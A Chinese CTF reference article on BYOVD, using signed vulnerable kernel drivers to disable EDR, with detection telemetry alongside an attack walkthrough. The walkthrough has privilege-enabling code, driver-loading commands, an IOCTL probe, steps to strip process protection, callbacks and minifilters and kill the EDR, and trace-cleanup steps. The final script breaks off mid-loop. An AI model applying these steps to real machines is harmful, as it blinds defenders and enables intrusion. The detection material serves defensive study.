---
title: "CTF Misc - BYOVD 与脆弱驱动击杀 EDR"
categories: ["misc"]
topics:
  - "BYOVD 脆弱驱动加载"
  - "SeLoadDriverPrivilege 启用"
  - "EPROCESS Protection 清除"
  - "minifilter 与内核回调摘除"
  - "易受攻击驱动阻止列表"
  - "驱动加载遥测与 CodeIntegrity"
signals:
  - "Sysmon 事件 6 的 ImageLoaded 指向非 Microsoft 签名的 .sys 且路径在 Users 或 ProgramData"
  - "系统日志 7045 出现 ServiceType 为 kernel driver、StartType 为 demand start 的新服务"
  - "bcdedit /enum {current} 输出包含 testsigning Yes 或 nointegritychecks Yes"
  - "Get-CimInstance Win32_DeviceGuard 返回 SecurityServicesRunning 包含 2"
  - "fltmc filters 中原有的 EDR minifilter 条目消失或 Instances 归零"
  - "Microsoft-Windows-CodeIntegrity/Operational 日志出现事件 3004"
  - "驱动文件 SHA256 命中 LOLDrivers 或微软阻止列表条目"
  - "EDR 主进程消失但对应服务仍处于 RUNNING 状态"
load_when: "已拿到本地管理员、需要判断能否用带签名的脆弱驱动关闭 EDR，或看到可疑 .sys 加载与内核回调消失时加载本文"
---

# CTF Misc - BYOVD 与脆弱驱动击杀 EDR

> **适用版本**：Windows 10 1909–22H2、Windows 11 21H2–24H2；驱动模型 WDM/KMDF 均可，内核结构偏移以目标 build 的符号为准
> **最后更新**：2026-12-13
> **覆盖**：驱动装载的四个门、脆弱驱动的三类原语、清 PsProtection/摘回调/杀进程的实际动作面、微软阻止列表与 HVCI 的封堵边界、驱动加载的检测遥测
> **参考**：LOLDrivers 数据集、微软驱动阻止规则文档、Sysmon 事件 6 定义、CodeIntegrity 事件表

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

BYOVD（Bring Your Own Vulnerable Driver）不是"免杀技术"，而是**用合法签名换内核执行权**的权限链：先让一个签名有效但实现有缺陷的驱动进内核，再用它的 IOCTL/内存原语去动 EDR。判断值不值得走这条路，先看四件事：能不能装驱动、装进去会不会被 CI 拦、目标 EDR 是 PPL 还是普通进程、以及日志面有没有被采集。

| 观察点 | 含义 | 下一步 |
| --- | --- | --- |
| `whoami /priv` 中 `SeLoadDriverPrivilege` 存在但 Disabled | 管理员令牌默认持有该特权但未启用，属于典型起点 | `AdjustTokenPrivileges` 启用后再走 SCM 或 `NtLoadDriver` |
| `bcdedit /enum {current}` 有 `testsigning Yes` | 已处于测试签名模式，自签驱动可加载 | 确认 Secure Boot 已关且 BitLocker 未因 PCR 变化锁盘 |
| `Get-CimInstance Win32_DeviceGuard` 的 `SecurityServicesRunning` 含 `2` | HVCI 开启，未签名驱动与内核动态代码都会被拒 | 放弃自签路线，改找已签名脆弱驱动或借测试机 |
| `Confirm-SecureBootUEFI` 返回 True | 固件级完整性开启，testsigning 无法生效 | 只能用微软签名的驱动，或先改固件策略（通常不可行） |
| Sysmon 6 的 `Signed` 为 false 或 `SignatureStatus` 非 Valid | 该驱动加载时未通过签名校验，说明 CI 已被绕过 | 复盘它是怎么过的：测试签名、旧缓存还是 CI 策略缺口 |
| 7045 的 `ImagePath` 落在 `C:\Users\`、`C:\ProgramData\`、`C:\Windows\Temp\` | 驱动文件不在 `System32\drivers`，非常规部署 | 结合 4697 与文件创建时间定位落地阶段 |
| `fltmc filters` 里某 EDR 的 minifilter 高度为 0 或消失 | 文件过滤驱动被摘，后续文件操作不再被记录 | 检查 `FltEnumerateFilters` 结果与 EDR 服务状态是否矛盾 |
| EDR 主进程不存在但服务仍 RUNNING | 内核级强杀（清保护后 `ZwTerminateProcess`），非 SCM 停止 | 查 Sysmon 5 有无该进程的 Terminate 事件及调用者 |
| CodeIntegrity/Operational 有 3004 | 有内核镜像被 CI 拒绝加载 | 读事件里的文件名与策略名，区分签名失败与策略拦截 |
| 目标 build 为 Win11 22H2 及以上且装有内存完整性 | VDBL 默认生效的概率高，已知脆弱驱动哈希被拦 | 用 `CiTool -lp -json` 看策略是否包含 Microsoft Windows Driver Policy |

Triage 的顺序建议是：**先确认 CI 状态，再确认特权，最后才确认驱动可用性**。顺序反了会在"驱动能打开但进程杀不掉"上浪费大量时间——那通常是 PsProtection 没清，而不是驱动没加载。

## 核心知识点

### 驱动装载路径与四个门

内核驱动进入系统只有两条正规路径：SCM（`sc create`/`sc start`，底层 `NtLoadDriver`）和 PnP 安装（`pnputil /add-driver`）。两条路径最终都落到 `NtLoadDriver`，差别只在日志和 INF 处理。服务式装载要求先写注册表：

```text
HKLM\SYSTEM\CurrentControlSet\Services\<Name>
  Type        = 0x00000001   ; SERVICE_KERNEL_DRIVER
  Start       = 0x00000003   ; SERVICE_DEMAND_START
  ErrorControl= 0x00000001   ; SERVICE_ERROR_NORMAL
  ImagePath   = \??\C:\path\drv.sys
```

`ImagePath` 必须带 `\??\` 或 `\SystemRoot\` 前缀，裸路径会被解析成相对路径而报 `ERROR_FILE_NOT_FOUND (2)`。

四个门依次是：

1. **特权门**：`NtLoadDriver` 检查调用者令牌的 `SeLoadDriverPrivilege`。管理员默认持有但**禁用**，必须 `LookupPrivilegeValue` + `AdjustTokenPrivileges` 打开，否则返回 `STATUS_PRIVILEGE_NOT_HELD (0xC0000061)`。
2. **签名门**：x64 上自 Vista 起强制 KMCS。Windows 10 1607 之后新提交的驱动必须由微软 Dev Portal 签名，交叉签名证书路线对 2015-07-29 之后签发的证书不再被接受。
3. **CI 策略门**：WDAC/HVCI 的策略可以按哈希、按签名者、按文件路径拒绝加载，命中时 `NtLoadDriver` 返回 `STATUS_INVALID_IMAGE_HASH (0xC0000428)`，SCM 侧表现为 `sc start` 报 577 或 1275。
4. **HVCI 门**：内存完整性开启时，内核页必须 W^X，且可执行页必须由有效签名镜像支撑；驱动里自解密 stub、运行时改页属性为可执行都会失败。

理解这四门的意义在于：BYOVD 的核心不是"破解签名"，而是**找已经过门的驱动**。因此目标驱动的签名主体通常是显卡、主板、监控、风扇控制、RGB 灯效这类厂商，它们的共同点是驱动功能需要内核内存访问且更新缓慢。

### 脆弱驱动的三类原语

公开的脆弱驱动漏洞形态高度集中在三类，识别驱动能做什么比记住驱动名字更有用：

| 原语 | 典型实现缺陷 | 能达成的效果 | 验证方式 |
| --- | --- | --- | --- |
| 任意内核内存读写 | `METHOD_NEITHER` 的 IOCTL 直接把 `Irp->UserBuffer` 当内核地址用，不 `ProbeForRead/Write` | 读 EPROCESS、改 Token、改 PsProtection、patch 代码 | 用合法地址与非法地址各发一次，非法地址不蓝屏即说明未校验 |
| 任意物理内存映射 | `MmMapIoSpace` 的物理地址来自用户参数，未限制范围 | 绕过虚拟地址保护读内核结构、改页表 | 传入高于实际物理内存的地址，看是否返回 `STATUS_INVALID_PARAMETER` |
| 受限但足够的 IOCTL | 只暴露"结束进程""读 MSR""写 CR"等单一功能 | 直接杀 PPL 进程、读内核基址 | 核对 IOCTL 功能码表与 DeviceType |

`CTL_CODE(DeviceType, Function, Method, Access)` 里 `Method` 是判定风险的第一眼：`METHOD_NEITHER (3)` 意味着 I/O 管理器不做缓冲区复制与探测，指针直达驱动；`METHOD_BUFFERED (0)` 至少有一层 `SystemBuffer` 复制，但仍可能缺长度校验。看到 `METHOD_NEITHER` 且 `Access` 含 `FILE_ANY_ACCESS`，基本可以认定这个驱动是高价值目标。

访问入口一般是 `\\.\<DeviceName>` 或 `\\.\GLOBALROOT\Device\<DeviceName>`。前者需要设备对象有符号链接（`IoCreateSymbolicLink`），后者走 GLOBALROOT 命名空间，能绕开部分基于符号链接名的监控。用 `CreateFileW` 打开失败时先查 `WinObj` 里的对象名，再看 DACL 是否只允许 `FILE_READ_DATA`。

### 击杀 EDR 的四个动作面

拿到内核读写后，能做的事情按"对 EDR 的伤害"排序如下：

**清 PsProtection。** PPL（Protected Process Light）进程靠 `EPROCESS.PsProtection` 的 `PS_PROTECTION` 字节阻止 `OpenProcess(PROCESS_TERMINATE)`。该字节布局是 Type(bit0–2)、Audit(bit3)、Signer(bit4–7)，Signer 为 `PsProtectedSignerAntimalware (3)` 或 `WinTcb (5)` 时普通管理员完全打不开。把整字节清零后，`OpenProcess` 立即可以拿到全权句柄，再 `TerminateProcess` 即可。偏移随 build 变化：Win10 1903/1909 常见 `0x6FA`，Win10 2004–21H2 常见 `0x87A`；Win11 各 build 差异大，必须用 `dt nt!_EPROCESS PsProtection` 在目标符号上核对后再写死。

**摘进程/线程/镜像通知回调。** `PsSetCreateProcessNotifyRoutineEx` 注册的回调存在 `nt!PspCreateProcessNotifyRoutine` 数组（64 项 `EX_CALLBACK`），每项结构里第二个指针就是例程地址；`PsSetLoadImageNotifyRoutine` 对应 `PspLoadImageNotifyRoutine`。把目标项清零后，后续进程创建不再产生 Sysmon 1/EDR 事件。注意数组本身受 PatchGuard 保护，直接改数组头会触发 bugcheck，实践中是改 `EX_CALLBACK->Routine` 指向的跳板或改回调函数自身的首字节。

**摘 minifilter。** 文件过滤驱动通过 `FltRegisterFilter` 注册，卸载只能由注册者调用 `FltUnregisterFilter`。BYOVD 的做法是遍历 `FltEnumerateFilters` 拿到的 `PFLT_FILTER` 链，把 `FLT_FILTER` 里的 `Operations` 回调表指针替换成空实现，或直接 patch `FltMgr` 的分发函数。这类操作在 `fltmc filters` 里可能仍显示条目存在，但高度为 0 或 `Instances` 不再拦截，判定要结合文件操作是否还被记录。

**摘对象回调。** `ObRegisterCallbacks` 在 `OBJECT_TYPE->CallbackList` 上挂 `OB_CALLBACK_ENTRY`，用于拦截 `OpenProcess`/`OpenThread` 句柄请求（EDR 靠它发现凭据窃取）。去掉对应 entry 后，`PROCESS_VM_READ` 请求不再被降权。

这四件事做完，EDR 的进程还在，但"看不见、拦不住、杀得掉"。反过来说，只要其中一件没做，EDR 往往能在别的环节把行为串起来。

### 微软的封堵面：VDBL、HVCI、WDAC

微软的应对不是封签名，而是把已知坏驱动做成策略：

- **易受攻击驱动阻止列表（VDBL）** 以 WDAC 策略形式落在 `%SystemRoot%\System32\CodeIntegrity\SiPolicy.p7b`，条目以文件哈希为主、辅以签名者规则。Windows 11 22H2 起在开启内存完整性的新装机上默认启用，Windows 10 需 HVCI 或企业侧通过 Intune/WDAC 部署。查当前状态用 `CiTool.exe -lp -json`，看是否存在 "Microsoft Windows Driver Policy"。
- **HVCI** 不只看签名，还看驱动是否可被虚拟化安全接受：内核不可有可写可执行页，不可在运行时生成代码。因此即使一个驱动签名有效，只要它依赖自修改代码，在 HVCI 机器上仍然加载失败。
- **Smart App Control**（Win11 22H2+，仅新装机可选）用云信誉判定，副作用是大量未签名/低信誉二进制被直接拒绝，但它与驱动加载是两条独立链路，不要混为一谈。

对攻击方而言，VDBL 的绕过点在于**哈希规则的局部性**：改一个字节就能破哈希，但会破 Authenticode；因此真正可行的是找列表中未收录的同厂商同型号驱动，或者找签名有效但版本较老的驱动——签名时间戳在证书有效期内即仍被接受。判断一个驱动是否会被拦，最省事的办法是先在测试机上 `sc start` 一次看 577/1275，再上目标。

### 加载后的痕迹与清理

驱动加载会在三个地方留痕，清理不干净等于自曝：

1. **服务注册表键**：`HKLM\SYSTEM\CurrentControlSet\Services\<Name>`，删除前先 `sc stop`，否则键会被 SCM 重新写回。
2. **`nt!MmUnloadedDrivers`**：卸载过的驱动会进这个环形表，保存基址与文件名。手工映射（kdmapper 类）不经过 `NtLoadDriver`，但仍可能留下 `PiDDBCacheTable` 条目与 `ci!g_KernelHashBucketList` 中的哈希缓存。
3. **设备对象与符号链接**：`\Device\<Name>`、`\??\<Name>`，用 `WinObj` 核对是否已随驱动卸载消失。

`fltmc`、`driverquery /v`、`Get-CimInstance Win32_SystemDriver` 三个视角查出来的结果并不总是一致：`driverquery` 读的是服务数据库，`fltmc` 读的是 Filter Manager 的运行时链表，前者删了后者可能还有残留实例。验证清理是否彻底，三个都要看。

### 检测侧：驱动加载的遥测面

BYOVD 在检测上其实很"响"，因为驱动加载是低频高价值事件：

- **Sysmon 6（DriverLoad）**：字段 `ImageLoaded`、`Hashes`（SHA256 等）、`Signed`、`Signature`、`SignatureStatus`。一条 `Signed=false` 的 6 号事件在正常终端上几乎不该出现。
- **Sysmon 1（ProcessCreate）** 与 **Sysmon 5（ProcessTerminate）**：前者用于对照父子链，后者能抓到"EDR 进程被非 SCM 方式终止"。
- **7045（System 日志）**：SCM 安装新服务时产生，字段含 `ServiceName`、`ImagePath`、`ServiceType`、`StartType`。用 `NtLoadDriver` 直连注册表预置键的方式**不会**产生 7045，这是排查时最容易漏的一点。
- **4697（Security 日志）**：需启用"审核安全系统扩展"，字段含 `Service File Name`、`Service Type`、`Service Start Type`、`Service Account`。
- **CodeIntegrity/Operational**：3004 是内核镜像被拒，3033 是用户态镜像被拒，3077 是策略拒绝加载，3099 是策略已加载。看到 3004 说明有人正在尝试，看到 3099 说明策略刚被更新。
- **ETW-TI**：provider `Microsoft-Windows-Threat-Intelligence`，GUID `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}`，只在 PPL 消费者下可订阅；它记录的是内存/进程/线程 API 的内核侧调用，BYOVD 本身不在其事件模型里，但"清保护后 OpenProcess + Terminate"这一串会以远程内存/句柄操作形态出现。
- **Defender**：1116（检测到恶意软件）、1117（已采取行动）；驱动相关的云判定通常落在 `Trojan:Win64/...` 或 `HackTool:Win64/...` 命名下。

实战中把 Sysmon 6 与 7045 做时间对齐，往往能直接还原"落地 → 注册服务 → 加载 → 动手"的四段式，比看内存更省事。

### 时效性：当前版本窗口与失效分层

- **分层口径**：L1 规范/机制层（驱动装载的四道门、`EPROCESS` 结构语义、回调注册模型是否还成立）｜L2 实现/库层（HVCI、VDBL 策略、KDU 与 LOLDrivers 里具体驱动的签名与哈希）｜L3 工具/环境层（Windows build、Secure Boot、内存完整性开关、Sysmon 与 CodeIntegrity 遥测）｜L4 题型/出题层（题面给日志让你还原四段式，还是理论问答）；L1 的机制不变，L2 的可用驱动集合每年都在缩。
- **L1｜驱动装载的四道门**：仍然成立。`SeLoadDriverPrivilege` 默认持有但禁用、必须 `AdjustTokenPrivileges` 打开；x64 自 Vista 起强制 KMCS，2015-07-29 之后签发的交叉签名证书不再被接受；CI 策略与 HVCI 分别卡哈希/签名者与内核页 W^X，四门的顺序与失败码（`0xC0000061`、`0xC0000428`）到 Win11 24H2 未变。
- **L1｜`PsProtection` 字节语义**：条件可用。Type（bit0–2）、Audit（bit3）、Signer（bit4–7）的位域定义稳定，Signer 为 `PsProtectedSignerAntimalware` 或 `WinTcb` 时普通管理员完全打不开句柄；但字段偏移随 build 变（Win10 1909 常见 0x6FA、2004–21H2 常见 0x87A，Win11 各 build 差异大），必须用目标符号 `dt nt!_EPROCESS PsProtection` 核对后再写。
- **L2｜VDBL（易受攻击驱动阻止列表）**：窗口收窄。它以 WDAC 策略形式落在 `SiPolicy.p7b`，Windows 11 22H2 起在开启内存完整性的新装机上默认部署，Win10 需 HVCI 或企业侧 Intune/WDAC 推送；命中时 `sc start` 报 577 或 1275，改一字节可破哈希但会破 Authenticode，可行空间只剩"同厂商未收录的同型号或老版本驱动"。
- **L2｜HVCI 与驱动兼容性**：窗口收窄。HVCI 要求内核页不可写可执行、可执行页必须由有效签名镜像支撑，自解密 stub、运行时改页属性、`MmMapIoSpace` 映射代码页都会失败；它不封签名，但把"能加载"的驱动集合压到很小，正文"选 HVCI 兼容驱动"的提醒在 2024 年后更关键。
- **L2｜LOLDrivers 与 KDU 内置驱动**：已失效（多数）。KDU 打包的驱动多已进 VDBL，2023 年后直接 `kdu -map` 在 Win11 22H2+ 上大概率得到 577/1275；可行做法是先在 LOLDrivers 里按 SHA256 与签名时间筛出未收录条目，再在测试机 `sc start` 验证一次，别拿仓库里的默认驱动直接打生产机。
- **L3｜Sysmon 6 与 7045 的分工**：仍然成立。Sysmon 6 的 `ImageLoaded`/`Hashes`/`Signed`/`SignatureStatus` 能抓到"签名无效的驱动被加载"，7045 只在 SCM 路径产生；用 `NtLoadDriver` 直连注册表预置键不产生 7045，只留 4697（需开审核）与 Sysmon 6，这是排查时最容易漏的一点。
- **L3｜PatchGuard 对回调数组的保护**：仍然成立。直接改 `PspCreateProcessNotifyRoutine` 数组头会在数分钟内触发 `KERNEL_SECURITY_CHECK_FAILURE`，只能改 `EX_CALLBACK->Routine` 指向的跳板或回调函数自身首字节；这条在 Win11 24H2 上同样成立，且 HVCI 开启后改函数体的成功率更低。
- **L3｜CodeIntegrity 事件码与策略查询**：仍然成立。3004 是内核镜像被拒、3033 是用户态镜像被拒、3077 是策略拒绝加载、3099 是策略已加载；`CiTool -lp -json` 看是否存在 "Microsoft Windows Driver Policy" 仍是判断 VDBL 是否生效的最快方式，只有 build 低于 1903 才需要退回看 `SiPolicy.p7b` 是否存在。
- **L3｜手动映射的残留面**：条件可用。kdmapper 类做法不走 `NtLoadDriver`，但会留下 `PiDDBCacheTable` 条目、`nt!MmUnloadedDrivers` 环形表记录与 `ci!g_KernelHashBucketList` 的哈希缓存，DSE 与内存扫描都能发现；清理这三处是 2023 年后这类路线能否存活的前提，而不是可选项。
- **L4｜题型**：条件可用。CTF 里几乎不给真内核环境，BYOVD 题多是"给 Sysmon 6 加 7045 与 CodeIntegrity 日志，让你还原落地、注册服务、加载、动手四段式"或"判断某驱动会不会被 VDBL 拦"；真打内核的场景只在靶场与红队演练里出现。
- **验证**：先跑 `Get-CimInstance Win32_DeviceGuard | Select SecurityServicesRunning` 看是否含 2（HVCI 开启），再 `CiTool.exe -lp -json` 找 "Microsoft Windows Driver Policy" 确认 VDBL 在列，最后在测试机用 `sc create` 加 `sc start` 加载一次候选驱动，577/1275 即被拦、返回 `RUNNING` 才算门全过——三步都过才说明本文的路线在当前 build 上仍成立。

## 攻击链与解题流程

### Step 1 侦察：确定能不能装驱动

**目的**：在动手前判定签名策略、虚拟化状态与已有驱动集合，避免在注定失败的机器上消耗时间。

**命令**：

```powershell
# 1. 虚拟化与 HVCI 状态
Get-CimInstance -ClassName Win32_DeviceGuard -Namespace root\Microsoft\Windows\DeviceGuard |
  Select-Object VirtualizationBasedSecurityStatus, SecurityServicesRunning, CodeIntegrityPolicyEnforcementStatus
# 2. 启动配置：testsigning / nointegritychecks / debug
bcdedit /enum "{current}"
# 3. Secure Boot 与 BitLocker
Confirm-SecureBootUEFI
Get-BitLockerVolume | Select-Object MountPoint, ProtectionStatus
# 4. 当前驱动与签名
Get-CimInstance Win32_SystemDriver | Where-Object State -eq 'Running' |
  Select-Object Name, PathName, StartMode, ServiceType
# 5. 现有 CI 策略
& "$env:SystemRoot\System32\CiTool.exe" -lp -json
```

**失败分支**：`Win32_DeviceGuard` 查询报 `Invalid namespace`，说明 WMI 提供者未注册，改用 `Get-ComputerInfo -Property DeviceGuard*` 或直接读注册表 `HKLM\SYSTEM\CurrentControlSet\Control\DeviceGuard`。`CiTool` 不存在说明 build 过旧（< 1903），改看 `%SystemRoot%\System32\CodeIntegrity\SiPolicy.p7b` 是否存在。

### Step 2 取权：启用 SeLoadDriverPrivilege 并建服务

**目的**：把"管理员"变成"能调用 `NtLoadDriver` 的上下文"，并为驱动准备注册表项。

**命令**：

```powershell
# 用 C# 片段启用特权（也可用 whoami /priv 确认状态）
Add-Type -TypeDefinition @"
using System;
using System.Runtime.InteropServices;
public class Priv {
  [DllImport("advapi32.dll", SetLastError=true)] public static extern bool OpenProcessToken(IntPtr p, uint a, out IntPtr t);
  [DllImport("advapi32.dll", SetLastError=true)] public static extern bool LookupPrivilegeValue(string s, string n, out long luid);
  [DllImport("advapi32.dll", SetLastError=true)] public static extern bool AdjustTokenPrivileges(IntPtr t, bool d, ref TP n, uint l, IntPtr p, IntPtr r);
  [StructLayout(LayoutKind.Sequential)] public struct TP { public uint Count; public long Luid; public uint Attr; }
  public static bool Enable() {
    IntPtr tok; long luid;
    if (!OpenProcessToken(System.Diagnostics.Process.GetCurrentProcess().Handle, 0x28, out tok)) return false;
    if (!LookupPrivilegeValue(null, "SeLoadDriverPrivilege", out luid)) return false;
    TP tp = new TP { Count = 1, Luid = luid, Attr = 2 };
    return AdjustTokenPrivileges(tok, false, ref tp, 0, IntPtr.Zero, IntPtr.Zero);
  }
}
"@
[Priv]::Enable()

# 建服务（ImagePath 必须是 \??\ 前缀）
sc.exe create Vdrv type= kernel start= demand error= normal binPath= "\??\C:\ProgramData\vdrv.sys"
sc.exe start Vdrv
```

**失败分支**：`sc start` 报 `[SC] StartService 失败 577` 表示镜像哈希不被信任，先查是否被 VDBL 命中；报 `1275` 表示被策略阻止，看 CodeIntegrity 3004 的策略名；报 `5` 表示特权未真正启用（`AdjustTokenPrivileges` 返回 true 但 `GetLastError` 为 `ERROR_NOT_ALL_ASSIGNED`，说明令牌里没有该特权，需要换提权路径）。

### Step 3 入手：打开设备并确认原语

**目的**：确认设备对象可访问、IOCTL 通道可用，且驱动确实没做地址校验，再决定用它做哪件事。

**命令**：

```python
import ctypes, struct
from ctypes import wintypes

k32 = ctypes.WinDLL("kernel32", use_last_error=True)
k32.CreateFileW.restype = wintypes.HANDLE
h = k32.CreateFileW(r"\\.\Vdrv", 0xC0000000, 0, None, 3, 0, None)
if h == -1:
    raise SystemExit(f"open failed: {ctypes.get_last_error()}")

def ioctl(code, inbuf: bytes, outlen=0x100):
    n = wintypes.DWORD(0)
    out = ctypes.create_string_buffer(outlen)
    ok = k32.DeviceIoControl(h, code, inbuf, len(inbuf), out, outlen, ctypes.byref(n), None)
    return ok, n.value, out.raw[:n.value]

# 先用驱动文档里的查询类功能码验证通道；不要用已知 exploit 的功能码
ok, n, data = ioctl(0x00220000, b"")
print(ok, n, data[:16].hex())
# 关键验证：传一个明显非法的内核地址，若返回成功而不是 STATUS_INVALID_PARAMETER，
# 说明驱动没做 Probe，可写任意地址
ok, n, data = ioctl(0x00220004, struct.pack("<Q", 0xFFFFFFFFFFFFFFFF) + struct.pack("<I", 4))
print("no-probe?", ok, n)
```

**失败分支**：`CreateFileW` 返回 `ERROR_ACCESS_DENIED (5)` 说明设备 DACL 只给 SYSTEM，需要先拿 SYSTEM 令牌（服务账户或 `CreateProcessWithTokenW`）；返回 `ERROR_FILE_NOT_FOUND (2)` 说明符号链接名不对，去 `WinObj` 的 `\GLOBALROOT\Device` 下找真实对象名；`DeviceIoControl` 返回 `ERROR_INVALID_FUNCTION (1)` 说明功能码不对，反查驱动的 `IRP_MJ_DEVICE_CONTROL` 分发表。

### Step 4 动手：清保护、摘回调、杀进程

**目的**：按依赖顺序拆除 EDR 的三层防护，每步都要能独立验证，失败时便于回退。

**命令**：

```text
# 伪代码：顺序固定，每步失败要能停住
1) 取 ntoskrnl 基址：EnumDeviceDrivers / NtQuerySystemInformation(SystemModuleInformation)
2) 任意读遍历 ActiveProcessLinks，按 ImageFileName 匹配目标（该字段在 EPROCESS+0x5A8 附近，随 build 变）
3) 读 PsProtection 字节（本 build 偏移），确认 Signer 非 0
4) 写 0 到 PsProtection；立刻用 OpenProcess(PROCESS_TERMINATE) 验证句柄是否可开
5) 摘回调：定位 PspCreateProcessNotifyRoutine，逐项比对 Routine 是否落在 EDR 驱动地址区间
6) 摘 minifilter：FltEnumerateFilters 遍历，替换 Operations 回调
7) 最后 TerminateProcess；顺序颠倒会让 EDR 先收到进程终止告警
```

**失败分支**：写完 PsProtection 后 `OpenProcess` 仍返回 `ERROR_ACCESS_DENIED (5)`，说明写的偏移不对（写到相邻字段）或 PPL 由内核额外校验，回到符号重新确认偏移；摘回调后 Sysmon 仍产生 1 号事件，说明 EDR 走的是 ETW-TI 而非 notify routine，需要改从 `EtwEventWrite`/provider 侧处理；`FltEnumerateFilters` 拿不到目标 filter，说明目标根本没用 minifilter，转去查它的用户态 hook。

### Step 5 收尾：清痕迹并核对遥测

**目的**：确认没有留下可直接关联的服务键、设备对象与日志，同时确认动作是否真的生效。

**命令**：

```powershell
sc.exe stop Vdrv
sc.exe delete Vdrv
Remove-Item -Force C:\ProgramData\vdrv.sys
fltmc filters
Get-CimInstance Win32_SystemDriver | Where-Object Name -like 'Vdrv*'
wevtutil qe System /q:"*[System[(EventID=7045)]]" /c:5 /rd:true /f:text
Get-WinEvent -LogName "Microsoft-Windows-CodeIntegrity/Operational" -MaxEvents 20 |
  Where-Object Id -in 3004,3033,3077,3099 | Format-Table TimeCreated,Id,Message -Wrap
```

**失败分支**：`sc delete` 报 `1072`（标记删除但服务仍在运行）说明驱动没停干净，需要先卸载驱动再删键；`fltmc` 报 `0x80070424` 说明 Filter Manager 服务异常，通常是刚才的 patch 打断了 `FltMgr`，此时机器大概率已经不稳定，优先保存现场而不是继续操作。

## 常见变体与绕过

1. **`NtLoadDriver` 直连注册表** → 适用条件：已有管理员且能写 `HKLM\SYSTEM`；与主线的差异是不产生 7045，只留 4697（若开启审核）与 Sysmon 6，隐蔽性更好但需要自己维护服务键。
2. **借用厂商已加载的脆弱驱动** → 适用条件：目标机器本来就有该厂商工具（灯效、风扇、监控）；差异是完全没有加载事件，只有设备访问，检测上只剩句柄与 IOCTL 行为。
3. **手动映射（kdmapper 类）** → 适用条件：需要绕过服务式加载与文件落地；差异是不走 `NtLoadDriver`，但必须清理 `PiDDBCacheTable`、`MmUnloadedDrivers`、`ci!g_KernelHashBucketList` 三处痕迹，否则 DSE 与内存扫描都能发现。
4. **白签名驱动 + 自带漏洞利用链** → 适用条件：目标开启 HVCI 但未开 VDBL；差异是必须选 HVCI 兼容的驱动（无 RWX、无动态代码），可用的驱动集合大幅缩小。
5. **改 PsProtection 而非杀进程** → 适用条件：只需要对 EDR 进程做 `PROCESS_VM_READ` 或注入；差异是不触发进程终止告警，但句柄请求可能被对象回调记录。
6. **只摘 minifilter 不杀进程** → 适用条件：目标是隐藏文件落地而非瘫痪 EDR；差异是日志里 EDR 进程仍在，只有文件事件缺失，容易被"事件密度下降"规则发现。
7. **只摘 ETW 提供者** → 适用条件：EDR 主要依赖 ETW-TI；差异是不动内核回调，风险更低但覆盖面窄，且 ETW-TI 由内核侧保护，用户态 patch 无效。
8. **Token 替换（改 EPROCESS.Token）** → 适用条件：需要 SYSTEM 上下文而不想启动新进程；差异是不产生新进程事件，但 Token 指针指向的 `TOKEN` 结构有引用计数，替换后原 token 泄漏会导致退出时蓝屏。
9. **物理内存直读凭据** → 适用条件：只读原语，不需要写内核；差异是完全不触碰 EPROCESS，检测面只剩驱动自身加载，但解析 `lsass` 内存布局的成本高。

## 工具与脚本模板

| 工具 | 用途 | 关键参数或用法 |
| --- | --- | --- |
| LOLDrivers（loldrivers.io） | 查已知脆弱驱动的哈希、签名者、利用类型 | 按 SHA256 或驱动名检索，导出 CSV 做本地比对 |
| KDU（hfiref0x） | 集成多个脆弱驱动的加载与利用封装 | `kdu -list`、`kdu -map <driver>`，注意其内置驱动多已进 VDBL |
| WinObj（Sysinternals） | 查看 `\Device`、`\GLOBALROOT` 对象与符号链接 | 以管理员运行，确认设备名与 DACL |
| Process Explorer | 看进程 Protection 列与签名 | 打开 `Protection` 列，PPL 进程显示 `PsProtectedSigner*` |
| `sc.exe` | 服务式加载/卸载，观察 577/1275 | `sc create/start/stop/delete`，`sc qc` 看配置 |
| `fltmc` | 列 minifilter、高度、实例数 | `fltmc filters`、`fltmc instances -f <name>` |
| `driverquery /v` | 驱动服务清单与路径 | 与 `Win32_SystemDriver` 交叉验证 |
| Sysinternals Sigcheck | 批量验证驱动签名与时间戳 | `sigcheck -a -q -s C:\Windows\System32\drivers` |
| CiTool | 查看已部署 CI 策略 | `CiTool -lp -json`，确认 VDBL 是否在列 |
| WinDbg / kd | 核对 EPROCESS 字段偏移 | `dt nt!_EPROCESS PsProtection`、`dt nt!_EPROCESS Token` |
| API Monitor | 观察设备 IOCTL 与参数 | 过滤 `DeviceIoControl`，看功能码与缓冲区 |
| PE-sieve | 事后检查内核无关的用户态异常 | `pe-sieve /pid <pid>`，确认无注入残留 |

下面脚本做"驱动候选盘点的静态部分"：给定一个目录，输出每个 `.sys` 的哈希、签名目录偏移、时间戳与是否命中本地 LOLDrivers 清单。输入是驱动目录与可选 CSV，输出为表格行，不加载任何驱动。

```python
#!/usr/bin/env python3
"""盘点候选 .sys：哈希、PE 时间戳、签名表存在性、LOLDrivers 命中。
用法: python3 byovd_inventory.py C:\\drivers lol.csv
CSV 需含 sha256 列（LOLDrivers 导出即为该列名）。"""
import csv, hashlib, os, struct, sys

def pe_info(data):
    if data[:2] != b"MZ":
        return None
    e_lfanew = struct.unpack_from("<I", data, 0x3C)[0]
    if data[e_lfanew:e_lfanew + 4] != b"PE\0\0":
        return None
    coff = e_lfanew + 4
    machine, nsec = struct.unpack_from("<HH", data, coff)
    tds = struct.unpack_from("<I", data, coff + 4)[0]
    opt = coff + 20
    magic = struct.unpack_from("<H", data, opt)[0]
    ddir = opt + (112 if magic == 0x20B else 96)          # PE32+ 是 112，PE32 是 96
    sec_off, sec_size = struct.unpack_from("<II", data, ddir + 4 * 8)  # index 4 = security
    return {"machine": machine, "ts": tds, "cert_off": sec_off,
            "cert_len": sec_size, "nsec": nsec}

def main():
    root = sys.argv[1]
    known = {}
    if len(sys.argv) > 2 and os.path.exists(sys.argv[2]):
        with open(sys.argv[2], newline="", encoding="utf-8") as f:
            for row in csv.DictReader(f):
                h = (row.get("sha256") or row.get("SHA256") or "").strip().lower()
                if h:
                    known[h] = row.get("filename") or row.get("name") or "?"
    for dirpath, _, files in os.walk(root):
        for name in files:
            if not name.lower().endswith(".sys"):
                continue
            path = os.path.join(dirpath, name)
            try:
                blob = open(path, "rb").read()
                info = pe_info(blob)
            except OSError as exc:
                print(f"ERR  {path}  {exc}")
                continue
